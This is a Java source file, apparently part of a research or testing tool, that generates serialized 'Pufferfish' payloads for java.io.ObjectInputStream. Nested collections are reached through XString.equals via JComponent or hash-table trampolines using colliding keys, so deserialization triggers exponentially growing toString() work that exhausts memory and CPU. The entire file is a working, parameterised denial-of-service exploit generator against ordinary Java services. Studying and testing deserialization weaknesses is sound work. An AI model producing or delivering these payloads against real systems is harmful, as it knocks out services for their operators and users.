package dsdos;

import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collection;
import java.util.Collections;
import java.util.HashMap;
import java.util.Hashtable;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;

/**
 * Pufferfish (Dietrich et al., ECOOP 2017) for java.io.ObjectInputStream.
 *
 * The graph is the one of SerialDOS: `depth` levels of `width` nodes, every node of a level
 * containing every node of the next level. Here the child-recursive method is toString(),
 * which returns a string that holds the text of every path, so the computation consumes
 * memory as well as time (it is resource-monotonic).
 *
 * The JDK has no known readObject that calls toString() on an object of the stream directly.
 * The payload therefore reaches toString() through equals(): XString.equals(Object) of the
 * java.xml module compares its own string with the other object's toString(). The trampoline
 * calls that equals():
 *
 * - jcomponent: JComponent.readObject puts its client properties into an ArrayTable, which
 *   compares a new key with the earlier keys by equals() alone, without hashing them.
 * - hashmap, hashtable, concurrenthashmap: the hash table holds two HashMaps whose hash codes
 *   collide ("yy" and "zZ" have the same hash code), so rebuilding it compares them with
 *   AbstractMap.equals, which compares their values. Computing their hash codes first hashes
 *   the top node, so with a node whose hashCode() is child-recursive, the work of SerialDOS
 *   runs before toString() is reached. A node that keeps the identity hash code of Object,
 *   such as ArrayDeque, avoids it.
 */
final class Pufferfish implements Technique {
    static final String[] NODES = {
        "arraydeque", "arraylist", "linkedlist", "vector", "copyonwritearraylist", "hashset", "linkedhashset"};
    static final String[] TRAMPOLINES = {"jcomponent", "hashmap", "hashtable", "concurrenthashmap"};
    static final String[] MARKERS = {"all", "needed"};

    static final String XSTRING = "com.sun.org.apache.xpath.internal.objects.XString";

    @Override
    public String id() {
        return "java/jdk/pufferfish";
    }

    @Override
    public String summary() {
        return "Nested collections whose toString() result grows exponentially with depth (memory and CPU)";
    }

    @Override
    public String doc() {
        return "docs/techniques/pufferfish/java/jdk.md";
    }

    @Override
    public List<Param> params() {
        return Arrays.asList(
                Param.integer("depth", 40, 1, 10000, "Number of levels of nodes"),
                Param.integer("width", 2, 2, 64, "Number of nodes per level; each contains all nodes of the next level"),
                Param.choice("node", "arraydeque", NODES, "Collection class of the nodes"),
                Param.choice("trampoline", "jcomponent", TRAMPOLINES,
                        "Class whose readObject calls XString.equals with the top node, which calls its toString():"
                                + " jcomponent compares by equals() alone; the hash tables hash the top node first"),
                Param.choice("marker", "all", MARKERS,
                        "all: a string in every node but the first of each level; needed: only in nodes whose"
                                + " parents are sets, which would otherwise keep one of the equal nodes"));
    }

    @Override
    @SuppressWarnings({"rawtypes", "unchecked"})
    public byte[] generate(Map<String, Object> params) throws Exception {
        long depth = (Long) params.get("depth");
        int width = ((Long) params.get("width")).intValue();
        String node = (String) params.get("node");
        String trampoline = (String) params.get("trampoline");
        boolean allMarkers = params.get("marker").equals("all");

        // The top node is the object whose toString() XString.equals calls. It is placed into
        // the trampoline while it is still empty, so that building the trampoline (which calls
        // equals and toString() as well) stays cheap; the levels are added to it afterwards.
        Collection top = newNode(node);
        // JComponent.writeObject looks up its client properties before it writes them, and the
        // lookup calls XString.equals, so the panel holds an empty placeholder in place of the
        // top node, and the stream writes the top node in its place.
        final Collection placeholder = trampoline.equals("jcomponent") ? newNode(node) : top;
        Object root = newTrampoline(trampoline, newXString(), placeholder);

        List<Collection> parents = Collections.singletonList(top);
        for (long level = 0; level < depth; level++) {
            boolean hashedParent = SerialDos.isSetOrMap(node);
            List<Collection> nodes = new ArrayList<Collection>(width);
            for (int i = 0; i < width; i++) {
                Collection n = newNode(node);
                if (i > 0 && (allMarkers || hashedParent)) n.add(String.valueOf(i));
                nodes.add(n);
            }
            for (Collection parent : parents) parent.addAll(nodes);
            parents = nodes;
        }

        ByteArrayOutputStream bytes = new ByteArrayOutputStream();
        final Collection replacement = top;
        ObjectOutputStream out = new ObjectOutputStream(bytes) {
            {
                enableReplaceObject(true);
            }

            @Override
            protected Object replaceObject(Object obj) {
                return obj == placeholder ? replacement : obj;
            }
        };
        out.writeObject(root);
        out.close();
        return bytes.toByteArray();
    }

    @SuppressWarnings("rawtypes")
    static Collection newNode(String kind) {
        if (kind.equals("arraydeque")) return new ArrayDeque();
        return SerialDos.newNode(kind);
    }

    /** An XString of the java.xml module; the jar's manifest exports its package (Add-Exports). */
    static Object newXString() throws Exception {
        return Class.forName(XSTRING).getConstructor(String.class).newInstance("");
    }

    /**
     * The trampoline: an object whose readObject leads to xstring.equals(top).
     * ArrayTable and Hashtable call existing.equals(added) and HashMap calls
     * added.equals(existing). ConcurrentHashMap calls added.equals(existing) too, but its
     * readObject adds the entries in the reverse order of the stream. AbstractMap.equals compares the values of the receiver's
     * first key ("yy") first, so the receiver maps "yy" to the XString.
     */
    @SuppressWarnings({"rawtypes", "unchecked"})
    static Object newTrampoline(String kind, Object xstring, Object top) throws Exception {
        if (kind.equals("jcomponent")) {
            javax.swing.JPanel panel = new javax.swing.JPanel();
            panel.putClientProperty(xstring, "1");
            panel.putClientProperty(top, "2");
            return panel;
        }
        // "yy" and "zZ" have the same hash code, so the two maps have the same hash code
        // whatever the hash codes of the XString and the top node are.
        HashMap receiver = new HashMap();
        receiver.put("yy", xstring);
        receiver.put("zZ", top);
        HashMap other = new HashMap();
        other.put("yy", top);
        other.put("zZ", xstring);
        Map table;
        if (kind.equals("hashmap")) table = new HashMap();
        else if (kind.equals("hashtable")) table = new Hashtable();
        else if (kind.equals("concurrenthashmap")) table = new ConcurrentHashMap();
        else throw new IllegalArgumentException(kind);
        boolean existingIsReceiver = !kind.equals("hashmap");
        table.put(existingIsReceiver ? receiver : other, "1");
        table.put(existingIsReceiver ? other : receiver, "2");
        return table;
    }
}
